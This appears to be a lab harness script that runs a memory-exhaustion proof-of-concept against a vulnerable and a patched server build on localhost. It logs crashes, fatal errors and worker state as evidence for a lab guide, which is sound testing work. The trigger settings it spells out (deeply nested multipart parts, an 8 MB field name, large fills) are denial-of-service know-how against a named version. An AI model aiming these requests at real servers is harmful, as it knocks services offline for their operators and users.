#!/usr/bin/env bash
# A/B run: the same three requests against the vulnerable and the fixed build.
# Writes fresh logs and a transcript to evidence/. This is the script that
# produced the quoted output in ../LAB-GUIDE.md.
#
#   ./run-experiments.sh           # both builds, ~15 s per build
#   ./run-experiments.sh 8.4.26    # one build
#
# Requires the range to be built (range/build-range.sh with no arguments).
set -u
HERE="$(cd "$(dirname "$0")" && pwd)"
PREFIX="${P2S_PREFIX:-$HOME/.local/p2s}"
OUT="$HERE/evidence"
BUILDS=("${1:-8.4.26}" "${2:-8.4.27}")
mkdir -p "$OUT"

wait_up() {
  for _ in $(seq 1 40); do
    curl -fsS -o /dev/null "http://127.0.0.1:${P2S_PORT:-8080}/" && return 0
    sleep 0.25
  done
  echo "range did not come up" >&2
  return 1
}

run_build() {
  local v="$1" log="$PREFIX/$1/logs" tag
  tag="$( [ "$v" = "8.4.26" ] && echo vuln || echo fixed )-$v"
  "$HERE/range/build-range.sh" --stop >/dev/null 2>&1 || true
  "$HERE/range/build-range.sh" --start "$v" >/dev/null
  wait_up || return 1
  : > "$log/access_log"; : > "$log/error_log"      # start from an empty log
  local transcript="$OUT/$tag-transcript.txt"
  : > "$transcript"

  echo "### build $v" | tee -a "$transcript"
  ps -eo pid,ppid,cmd | grep "[h]ttpd -f" | tee -a "$transcript"
  echo | tee -a "$transcript"

  echo "--- check" | tee -a "$transcript"
  "$HERE/poc/oom_trigger.py" --check 2>&1 | tee -a "$transcript"

  echo "--- nested empty-file multipart, 3 attempts" | tee -a "$transcript"
  for i in 1 2 3; do
    "$HERE/poc/oom_trigger.py" --trigger --parts 300 --depth 40 2>&1 | tee -a "$transcript"
  done

  echo "--- single 8 MB field name (urlencoded)" | tee -a "$transcript"
  "$HERE/poc/oom_trigger.py" --trigger --urlencoded --huge-name-bytes 8000000 2>&1 | tee -a "$transcript"

  echo "--- real file part + 20 MB fill (session path)" | tee -a "$transcript"
  "$HERE/poc/oom_trigger.py" --trigger --real-file --fill 20000000 2>&1 | tee -a "$transcript"

  sleep 0.5
  echo "--- workers after the run" | tee -a "$transcript"
  ps -eo pid,ppid,cmd | grep "[h]ttpd -f" | tee -a "$transcript"
  echo "--- php fatals" | tee -a "$transcript"
  grep -c "PHP Fatal error" "$log/error_log" | tee -a "$transcript"
  echo "--- segfaults" | tee -a "$transcript"
  grep -c "Segmentation fault" "$log/error_log" | tee -a "$transcript" || true
  echo "--- session files created before any script ran" | tee -a "$transcript"
  ls -1 /tmp/sess_* 2>/dev/null | wc -l | tee -a "$transcript"

  cp "$log/access_log" "$OUT/$tag-access.log"
  cp "$log/error_log" "$OUT/$tag-error.log"
  echo "wrote $OUT/$tag-*.log and -transcript.txt"
  "$HERE/range/build-range.sh" --stop >/dev/null 2>&1 || true
}

for v in "${BUILDS[@]}"; do
  [ -n "$v" ] && run_build "$v"
done
